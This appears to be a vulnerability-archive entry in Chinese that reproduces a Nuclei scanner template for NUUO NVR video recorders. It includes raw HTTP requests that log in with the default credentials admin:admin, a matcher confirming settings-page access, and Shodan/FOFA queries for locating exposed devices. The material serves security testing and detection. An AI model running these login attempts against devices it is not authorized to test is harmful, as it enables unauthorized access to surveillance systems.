---
title: 'nuuo-nvr-default-login: NUUO NVR - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NUUO NVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nuuo-nvr-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hPi4F4qSvDSLc1mcdw7e9If7X2L0I2hN3avhmJkjElP_dB4oLlPE1KYBleFg7xOgOXnpKloRt8GRuhBG9OI7m04
references:
- https://pentest-tools.com/vulnerabilities-exploits/nuuo-nvr-default-login_27297
- https://www.videoexpertsgroup.com/glossary/nuuo-default-ip-username-password
- https://www.cctvcamerapros.com/Nuuo-Mini-NVR-Password-Reset-Instructions-s/562.htm
- https://mynuuo.zendesk.com/hc/en-us/articles/115003336554--How-to-reset-NVRmini2-NVRsolo-NVRsolo-Plus-Admin-Password-or-Factory-Default
- https://nuuo.com/wp-content/uploads/2023/05/NVRsolo-Local-User-Manual.pdf
- https://www.networkwebcams.co.uk/content/pdf/nuuo/nuuo_nvrmini-2_user-manual_new.pdf
- https://cve.imfht.com/poc_detail/141bcf9e8d29c9d66027d2eb41b5465a09b0d485
---

# nuuo-nvr-default-login: NUUO NVR - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hPi4F4qSvDSLc1mcdw7e9If7X2L0I2hN3avhmJkjElP_dB4oLlPE1KYBleFg7xOgOXnpKloRt8GRuhBG9OI7m04) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NUUO NVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NUUO NVR systems are often deployed with default credentials (admin:admin).This template detects systems using these default credentials.

## PoC

```yaml
id: nuuo-nvr-default-login

info:
  name: NUUO NVR - Default Login
  author: ritikchaddha
  severity: high
  description: |
    NUUO NVR systems are often deployed with default credentials (admin:admin).This template detects systems using these default credentials.
  reference:
    - http://www.nuuo.com/
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"NUUO"
    fofa-query: title="NUUO"
  tags: nuuo,nvr,default-login,misconfig,vuln

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        GET /login.php HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        language=en&user={{username}}&pass={{password}}&submit=Login

      - |
        GET /setting.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "contains_all(body_3, 'cmd=logout', 'v_settings')"
          - "status_code_3 == 200 && status_code_2 == 302"
        condition: and
# digest: 4b0a00483046022100f4f17c6fcae7769f27f3fa34aa840719d80d9205040550eeacfa44ed7399412c02210097a9cb318791553b8fc9e846c73f40cf5df839dbe1c3df1e9b427dc2a462530d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nuuo-nvr-default-login-nuuo-nvr-default-login.yaml`](../../pocs/2025/2025_nuuo-nvr-default-login-nuuo-nvr-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nuuo-nvr-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/nuuo-nvr-default-login_27297
- https://www.videoexpertsgroup.com/glossary/nuuo-default-ip-username-password
- https://www.cctvcamerapros.com/Nuuo-Mini-NVR-Password-Reset-Instructions-s/562.htm
- https://mynuuo.zendesk.com/hc/en-us/articles/115003336554--How-to-reset-NVRmini2-NVRsolo-NVRsolo-Plus-Admin-Password-or-Factory-Default
- https://nuuo.com/wp-content/uploads/2023/05/NVRsolo-Local-User-Manual.pdf
- https://www.networkwebcams.co.uk/content/pdf/nuuo/nuuo_nvrmini-2_user-manual_new.pdf
- https://cve.imfht.com/poc_detail/141bcf9e8d29c9d66027d2eb41b5465a09b0d485
